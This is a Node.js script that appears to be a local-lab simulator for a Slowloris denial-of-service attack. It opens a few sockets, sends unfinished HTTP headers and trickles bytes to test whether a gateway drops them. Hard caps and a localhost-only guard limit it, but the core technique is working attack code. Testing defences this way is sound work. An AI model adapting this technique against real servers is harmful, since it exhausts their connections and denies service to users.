const net = require("net");

const host = process.env.SLOWLORIS_HOST || "127.0.0.1";
const port = Number(process.env.SLOWLORIS_PORT || 4000);
const connectionCount = clamp(process.env.SLOWLORIS_CONNECTIONS, 8, 1, 10);
const headerIntervalMs = clamp(process.env.SLOWLORIS_HEADER_INTERVAL_MS, 1_500, 500, 5_000);
const durationMs = clamp(process.env.SLOWLORIS_DURATION_MS, 12_000, 2_000, 30_000);

function clamp(value, fallback, minimum, maximum) {
  const parsed = Number(value);
  return Number.isFinite(parsed)
    ? Math.min(Math.max(Math.trunc(parsed), minimum), maximum)
    : fallback;
}

function assertLocalTarget(targetHost) {
  if (!["localhost", "127.0.0.1", "::1"].includes(targetHost)) {
    throw new Error(`Unsafe Slowloris target blocked: ${targetHost}. This local-lab simulator may only connect to 127.0.0.1.`);
  }
}

function openSlowConnection(index) {
  return new Promise((resolve) => {
    const socket = net.createConnection({ host, port });
    const startedAt = Date.now();
    let closed = false;
    let fragmentsSent = 0;
    let interval = null;

    function finish(status, error = "") {
      if (closed) return;
      closed = true;
      clearInterval(interval);
      socket.destroy();
      resolve({
        index,
        status,
        durationMs: Date.now() - startedAt,
        fragmentsSent,
        error
      });
    }

    socket.once("connect", () => {
      // Deliberately omit the final CRLF: this is an incomplete HTTP request,
      // not a request to the protected application.
      socket.write(`GET /api/export HTTP/1.1\r\nHost: ${host}\r\nUser-Agent: AvailabilityShield-Slowloris\r\nX-Connection-${index}: `);
      fragmentsSent += 1;

      interval = setInterval(() => {
        if (!socket.destroyed) {
          socket.write("x");
          fragmentsSent += 1;
        }
      }, headerIntervalMs);

      setTimeout(() => finish("finished"), durationMs);
    });

    socket.once("close", () => finish("closed-by-gateway"));
    socket.once("error", (error) => finish("error", error.code || error.message));
  });
}

async function main() {
  assertLocalTarget(host);

  console.log("\n=== Local Slowloris Simulation ===");
  console.log(`Target: ${host}:${port}`);
  console.log(`Connections: ${connectionCount} (bounded to 10)`);
  console.log(`Header fragments: every ${headerIntervalMs}ms; stop after ${durationMs}ms\n`);

  const results = await Promise.all(
    Array.from({ length: connectionCount }, (_, index) => openSlowConnection(index + 1))
  );

  results.sort((a, b) => a.index - b.index);
  for (const result of results) {
    console.log(
      `${String(result.index).padStart(2, "0")} status=${result.status} durationMs=${result.durationMs} fragments=${result.fragmentsSent}` +
      (result.error ? ` error=${result.error}` : "")
    );
  }

  console.log("\nSummary:");
  console.table({
    opened: connectionCount,
    closedByGateway: results.filter((item) => item.status === "closed-by-gateway").length,
    errors: results.filter((item) => item.status === "error").length,
    averageConnectionMs: Math.round(results.reduce((sum, item) => sum + item.durationMs, 0) / Math.max(results.length, 1))
  });
}

main().catch((error) => {
  console.error(error.message);
  process.exit(1);
});
